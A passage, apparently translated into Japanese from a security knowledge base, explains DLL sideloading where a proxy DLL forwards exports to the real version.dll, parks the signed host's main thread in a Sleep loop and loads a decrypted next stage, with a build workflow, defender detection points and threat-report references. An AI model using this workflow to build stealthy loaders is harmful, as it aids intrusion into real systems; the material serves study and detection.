## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>エクスポートプロキシとホストスレッドの待機を組み合わせた、署名済みホストのサイドローディング

一部のDLLサイドローディングチェーンでは、悪意のあるDLLが読み込まれた後にクラッシュするのではなく、正規ホストが後続の段階を正常に読み込めるだけの時間、稼働し続けるよう**安定性を高める工夫**が加えられています。<sup>[[11]](#references)</sup>

確認された手法
- 信頼されたEXEを、`version.dll`のような想定される依存関係名を持つ悪意のあるDLLと同じ場所に配置します。
- 悪意のあるDLLは、想定されるすべてのエクスポートを実際のシステムDLL（例：`%SystemRoot%\\System32\\version.dll`）へ**プロキシ転送**するため、インポート解決が成功し、ホストプロセスは正常に動作し続けます。
- 読み込み後、悪意のあるDLLは**ホストのエントリポイントにパッチを適用**し、メインスレッドが終了したりプロセスを終了させるコードパスを実行したりせず、無限の`Sleep`ループに入るようにします。
- 新しいスレッドが実際の悪意ある処理を行います。次段階のDLL名またはパスを復号し（RC4/XORが一般的）、`LoadLibrary`で起動します。

これが重要な理由
- 通常のDLLプロキシではAPI互換性を維持できますが、後続の段階に必要な時間だけホストが稼働し続けるとは限りません。
- メインスレッドを`Sleep(INFINITE)`で停止させると、ワーカースレッドでローダーが復号、ステージング、またはネットワークのブートストラップを行っている間、署名済みプロセスを常駐させる簡単な方法になります。
- 不審な`DllMain`だけを探していると、ホストのエントリポイントにパッチが適用された後に興味深い動作が起こり、セカンダリスレッドが開始されるこのパターンを見逃す可能性があります。

基本的なワークフロー
1. 署名済みのホストEXEをコピーし、ローカルディレクトリから読み込まれるDLLを特定します。
2. 同じ関数をエクスポートし、それらを正規のDLLに転送するプロキシDLLを作成します。
3. `DllMain(DLL_PROCESS_ATTACH)`で、ワーカースレッドを作成します。
4. そのスレッドからホストのエントリポイントまたはメインスレッドの開始ルーチンにパッチを適用し、`Sleep`を繰り返すようにします。
5. 次のステージのDLL名や設定を復号し、`LoadLibrary`を呼び出すか、ペイロードを手動でマップします。

防御側の調査ポイント
- 署名済みプロセスが`version.dll`などの一般的なライブラリを、`System32`ではなく自身のアプリケーションディレクトリから読み込んでいる。
- イメージの読み込み直後にプロセスのエントリポイントでメモリパッチが行われている。特に、`Sleep`/`SleepEx`へ転送するジャンプや呼び出しに注意します。
- プロキシDLLが作成したスレッドが、復号された名前を持つ2つ目のDLLに対して直ちに`LoadLibrary`を呼び出している。
- `ProgramData`、`%TEMP%`、展開済みアーカイブのパスなど、書き込み可能なステージングディレクトリ内のベンダー製実行ファイルと同じ場所に、すべてのエクスポートを備えたプロキシDLLが配置されている。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Red Canary – インテリジェンス・インサイト：2026年1月](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - TPQMAssistant.exeを利用した権限昇格](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store の TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT：DLLハイジャック](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – WindowsでのDLLハイジャック：シンプルなC言語の例](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticoreが欧州を標的とする新たなマルウェアを展開](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility：DLLハイジャックとWindowsヘルパーの遭遇](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [概念実証 – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals プロセス モニター](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – デジタル・ドッペルゲンガー：Gh0st RATを配布する進化するなりすましキャンペーンの分析](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – 利害の収束：東南アジアの政府機関を標的とする脅威クラスターの分析](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Ink Dragonの内部：ステルス性の高い攻撃作戦の中継ネットワークと内部構造を明らかにする](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Chrysalisバックドア：Lotus Blossomのツールキットを詳しく解説](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno ZipSlip → DLLハイジャックの連鎖](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – イランのAPT「Screening Serpens」を追跡：2026年のスパイ活動](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – `<appDomainManagerAssembly>`要素](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – `<appDomainManagerType>`要素](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – `<probing>`要素](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – `<bypassTrustedAppStrongNames>`要素](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – `<publisherPolicy>`要素](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – `<requiredRuntime>`要素](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – 電光石火：イラン紛争下におけるNimbus Manticoreの作戦](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – タスクのアクション](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 アプリケーション ドメイン マネージャー](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062、東南アジアの政府機関と重要インフラを標的に](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Elastic Defend 9.5.0を用いたWindows DLL検索順序ハイジャックの再構築と検出](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Native AOTによるネイティブ ライブラリの構築](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Native AOTによるネイティブ エクスポート](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – モジュール初期化子属性](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – ダイナミック リンク ライブラリの検索順序](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – PE形式](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – 正規ソフトウェアに埋め込まれたSectopRAT亜種を解明](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – LIGHTSHOWの窃取（パート1）](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [カスペルスキー・セキュアリスト – フラッシュホール作戦](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – XAMLベースの.NETローディングフレームワーク、NetamLoader](https://securelist.com/netamloader/121676)
- [36] [ESETの調査 – SlippyNunchucksがSogou入力メソッドのブランドプロモーション機能を乗っ取る](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
- [37] [ユニット42 – QUICとCovert：東南アジアの政府機関を標的とするHTTP/3を利用した新型RAT](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
